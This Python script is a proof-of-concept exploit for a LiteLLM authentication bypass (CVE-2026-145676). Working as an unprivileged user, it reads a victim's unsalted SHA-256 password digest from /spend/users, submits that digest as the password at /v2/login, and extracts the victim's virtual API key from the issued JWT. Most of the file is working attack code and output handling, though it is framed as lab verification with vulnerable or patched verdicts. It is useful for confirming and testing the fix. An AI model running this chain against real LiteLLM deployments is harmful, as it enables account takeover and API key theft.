#!/usr/bin/env python3
"""CVE-2026-145676 -- LiteLLM authentication bypass by replaying a stored
password digest.

What the product actually stores, read out of the sources rather than assumed:

  * `/user/new` takes no password at all.
  * `/user/update` in 1.82.0 stores the submitted value **verbatim**, so a
    password set that way sits in the column in plaintext.
  * `/onboarding/claim_token` in 1.82.0 does
    `hash_password = hash_token(token=data.password)` -- the SHA-256 digest --
    and writes that into `LiteLLM_UserTable.password`. This is the invitation
    flow, and it is what the advisory means by "unsalted SHA-256 password
    hashes".
  * `/v2/login` in 1.82.0 then accepts a login when the submitted string equals
    that column:

        if secrets.compare_digest(password, _password) or secrets.compare_digest(
            hash_token(password), _password
        ):

    With the column holding `sha256(pw)`, the **digest** satisfies the first
    comparison. Nothing is cracked; the stored value is submitted as-is.

1.83.0 closes both halves independently:

  * `verify_password()` scrypt-wraps new passwords and, for a legacy SHA-256
    column, compares `sha256(submitted) == stored` instead of the submitted
    string. Submitting the digest now fails, and submitting the plaintext
    succeeds but promotes the row to scrypt.
  * `_build_user_info_response` pops `password` from `/user/info`, so the
    digest cannot be read in the first place.

Either alone breaks the chain, and this PoC reports which one did.

Two states are exercised, and they are different bugs. `--setup invitation`
is the advisory's: the column holds a digest and the digest is replayed.
`--setup plaintext` is the other, pre-existing configuration. The PoC asserts
which one is in play from the column's shape, so a run cannot silently test the
wrong one.

Exit: 0 reproduced, 1 not vulnerable, 2 inconclusive.
"""

import argparse
import json
import sys
import urllib.error
import urllib.request

CVE = "CVE-2026-145676"

REPRODUCED = 0
NOT_VULNERABLE = 1
INCONCLUSIVE = 2

VERDICT_CODES = {"reproduced": REPRODUCED,
                 "not_vulnerable": NOT_VULNERABLE,
                 "inconclusive": INCONCLUSIVE}

VICTIM_EMAIL = "victim@example.com"


def request_json(url, timeout, method="GET", body=None, token=None):
    data = json.dumps(body).encode() if body is not None else None
    headers = {"Content-Type": "application/json"}
    if token:
        headers["Authorization"] = "Bearer %s" % token
    req = urllib.request.Request(url, data=data, method=method, headers=headers)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, json.loads(r.read()), None
    except urllib.error.HTTPError as e:
        try:
            return e.code, json.loads(e.read()), None
        except ValueError:
            return e.code, None, None
    except (urllib.error.URLError, TimeoutError, OSError) as e:
        return 0, None, "%s: %s" % (type(e).__name__, e)


def login_token(base, email, credential, timeout):
    """POST /v2/login and return the token the response sets as a cookie.

    The cookie, not the body: the body only carries a redirect URL, and the
    cookie is what a browser would then present on every subsequent request.
    """
    data = json.dumps({"username": email, "password": credential}).encode()
    req = urllib.request.Request(base + "/v2/login", data=data, method="POST",
                                 headers={"Content-Type": "application/json"})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            for part in (r.headers.get("Set-Cookie") or "").split(";"):
                part = part.strip()
                if part.startswith("token="):
                    return r.status, part[len("token="):], None
            return r.status, None, None
    except urllib.error.HTTPError as e:
        return e.code, None, None
    except (urllib.error.URLError, TimeoutError, OSError) as e:
        return 0, None, "%s: %s" % (type(e).__name__, e)


def jwt_claim(token, name):
    """Read one claim out of a JWT without verifying it.

    Verification is the target's job, not the PoC's: this reads the claim so the
    next request can be made with the value the target itself issued. A token
    the target will not honour fails at the next request, which is where the
    verdict is decided.
    """
    import base64
    try:
        payload = token.split(".")[1]
        payload += "=" * (-len(payload) % 4)
        return json.loads(base64.urlsafe_b64decode(payload)).get(name)
    except (IndexError, ValueError, TypeError):
        return None


def looks_like_scrypt(v):
    return isinstance(v, str) and v.startswith("scrypt:")


def looks_like_sha256(v):
    return (isinstance(v, str) and len(v) == 64
            and all(c in "0123456789abcdef" for c in v))


def run(args):
    rows = []

    def add(check, observed, expected, ok):
        rows.append({"check": check, "observed": observed,
                     "expected": expected, "ok": bool(ok)})

    base = args.url.rstrip("/")

    # --- 1. control: the victim's own login works -------------------------
    # Sends the plaintext the human knows. On 1.82.0 that hits the second
    # comparison (`hash_token(password) == stored`) when the column holds the
    # digest, and the first when it holds plaintext; either way a working
    # account must authenticate, or nothing below means anything.
    status, token, terr = login_token(base, VICTIM_EMAIL, args.victim_password,
                                      args.timeout)
    if terr is not None:
        add("the target answers /v2/login", terr[:100], "an HTTP response", False)
        return rows, "inconclusive"
    control_ok = status == 200 and token is not None
    add("control: the victim logs in with the real password",
        "HTTP %d%s" % (status, ", token issued" if token else ""),
        "HTTP 200 with a token", control_ok)
    if not control_ok:
        return rows, "inconclusive"

    # --- 2. the precondition: the stored value is readable ----------------
    # With the ATTACKER's key. The advisory's `PR:L` is an authenticated but
    # unprivileged caller; a read done with the victim's own session or the
    # master key would prove nothing about who can do it.
    #
    # `/spend/users` is the endpoint that answers here, and that is a measured
    # result rather than a choice. The advisory names `/user/info`,
    # `/user/update` and `/spend/users`; on both builds `/user/info` answers
    # 403 to a key reading a different user's row (route_checks.py, the
    # `route == "/user/info"` branch), so the cross-user read the advisory
    # describes does not happen through that one. `/spend/users` does answer,
    # and on 1.82.0 it hands over the unredacted row.
    status, body, err = request_json(
        base + "/spend/users?user_id=%s" % args.victim_user_id,
        args.timeout, token=args.attacker_key)
    if err is not None:
        add("read /spend/users as the attacker", err[:100], "an HTTP response",
            False)
        return rows, "inconclusive"

    # A list of rows, one per matching user.
    row = {}
    if isinstance(body, list) and body:
        row = body[0] if isinstance(body[0], dict) else {}
    elif isinstance(body, dict):
        row = body
    stored = row.get("password")

    # The column's shape decides which bug is in play. Assert it instead of
    # inferring it from the version, so a lab that seeded the wrong state
    # cannot report a pass.
    if looks_like_sha256(stored):
        state = "sha256 digest"
    elif looks_like_scrypt(stored):
        state = "scrypt"
    elif isinstance(stored, str) and stored:
        state = "plaintext"
    else:
        state = "absent"

    add("what the column holds",
        ("%s, %d chars" % (state, len(stored))) if isinstance(stored, str)
        else "absent (HTTP %d)" % status,
        "the stored value", state != "absent")

    if state == "absent":
        # The chain breaks here. On 1.83.0 that is by design: user_info pops
        # `password`. NOT_VULNERABLE is the honest call -- the attack needs
        # the stored value and this build does not hand it out.
        return rows, "not_vulnerable"

    # The lab seeds the state this script claims to test. If it disagrees, the
    # run is measuring something other than the CVE and must not report.
    if args.setup == "invitation" and state != "sha256 digest":
        add("the seeded state matches --setup %s" % args.setup, state,
            "sha256 digest", False)
        return rows, "inconclusive"
    if args.setup == "plaintext" and state != "plaintext":
        add("the seeded state matches --setup %s" % args.setup, state,
            "plaintext", False)
        return rows, "inconclusive"
    add("the seeded state matches --setup %s" % args.setup, state, state, True)

    # --- 3. the attack: the stored value submitted as the password --------
    status, stolen_token, terr = login_token(base, VICTIM_EMAIL, stored,
                                             args.timeout)
    if terr is not None:
        add("submit the stored value to /v2/login", terr[:100],
            "an HTTP response", False)
        return rows, "inconclusive"

    accepted = status == 200 and stolen_token is not None
    add("the stored value is accepted as the password",
        "HTTP %d%s" % (status, ", token issued" if stolen_token else ""),
        "HTTP 200 with a token", accepted)
    if not accepted:
        # The second independent fix: even if the value had leaked, scrypt
        # storage plus the sha256(input) comparison make it useless here.
        return rows, "not_vulnerable"

    # --- 4. what was gained -----------------------------------------------
    # A session cookie is not the prize; the virtual key inside it is. Measured:
    # the `/v2/login` JWT carries `key: sk-…`, a real virtual key minted for the
    # victim, and that key is what a caller can then use on the API surface.
    # The JWT itself is not accepted by `user_api_key_auth` ("expected to start
    # with 'sk-'"), so presenting the cookie would test the wrong thing and
    # report a failed bypass on a build that had in fact handed over the key.
    minted = jwt_claim(stolen_token, "key")
    add("the session carries a virtual key for the victim",
        ("%s…" % minted[:12]) if minted else "no key claim",
        "an sk- key", bool(minted and minted.startswith("sk-")))

    if not (minted and minted.startswith("sk-")):
        return rows, "inconclusive"

    status, me, _ = request_json(base + "/user/info", args.timeout, token=minted)
    me_info = me if isinstance(me, dict) else {}
    me_row = me_info.get("user_info") if isinstance(me_info.get("user_info"), dict) else me_info
    as_victim = (status == 200 and
                 (me_row.get("user_id") == args.victim_user_id
                  or me_row.get("user_email") == VICTIM_EMAIL))
    add("that key authenticates as the victim",
        "HTTP %d user_id=%r" % (status, me_row.get("user_id")),
        args.victim_user_id, as_victim)

    if accepted and as_victim:
        return rows, "reproduced"
    return rows, "inconclusive"


def emit(rows, verdict, args):
    code = VERDICT_CODES[verdict]
    if args.json:
        print(json.dumps({"cve": CVE, "verdict_code": code, "checks": rows},
                         indent=2))
        return
    print("%s -- LiteLLM authentication bypass by replaying a stored digest" % CVE)
    print("target %s  setup %s\n" % (args.url, args.setup))
    width = max(len(r["check"]) for r in rows) + 2
    for r in rows:
        print("  %-*s %-46s %-24s %s"
              % (width, r["check"], r["observed"][:46], r["expected"][:24],
                 "OK" if r["ok"] else "FAIL"))
    print()
    print("RESULT %d %s" % (code, {0: "REPRODUCED", 1: "NOT_VULNERABLE",
                                   2: "INCONCLUSIVE"}[code]))
    if code == REPRODUCED:
        print()
        print("The value the database stores was read by a different user and then")
        print("accepted at the login form. Knowing the password was never required.")


def main():
    p = argparse.ArgumentParser()
    p.add_argument("-u", "--url", required=True)
    p.add_argument("--victim-password", required=True,
                   help="the password a human would type for the victim account")
    p.add_argument("--attacker-key", required=True,
                   help="a low-privilege key belonging to a different user; the "
                        "stored value must be readable with this, not with the "
                        "victim's session or the master key")
    p.add_argument("--victim-user-id", default="victim-lab-user")
    p.add_argument("--setup", required=True, choices=("invitation", "plaintext"),
                   help="which pre-state the lab was seeded with: 'invitation' "
                        "is the advisory's SHA-256 column, 'plaintext' is the "
                        "other configuration and a different, lesser bug")
    p.add_argument("--timeout", type=float, default=20.0)
    p.add_argument("--expect", required=True, choices=("vulnerable", "patched"))
    p.add_argument("--json", action="store_true")
    args = p.parse_args()

    rows, verdict = run(args)
    emit(rows, verdict, args)

    # Spelled out rather than read out of VERDICT_CODES: the exit code is the
    # interface, and a caller has to be able to find it by reading main().
    if verdict == "reproduced":
        code = REPRODUCED
    elif verdict == "not_vulnerable":
        code = NOT_VULNERABLE
    else:
        code = INCONCLUSIVE

    expected = REPRODUCED if args.expect == "vulnerable" else NOT_VULNERABLE
    if code != expected:
        print("\nNOTE: --expect %s predicted %d, measured %d."
              % (args.expect, expected, code))
    return code


if __name__ == "__main__":
    sys.exit(main())
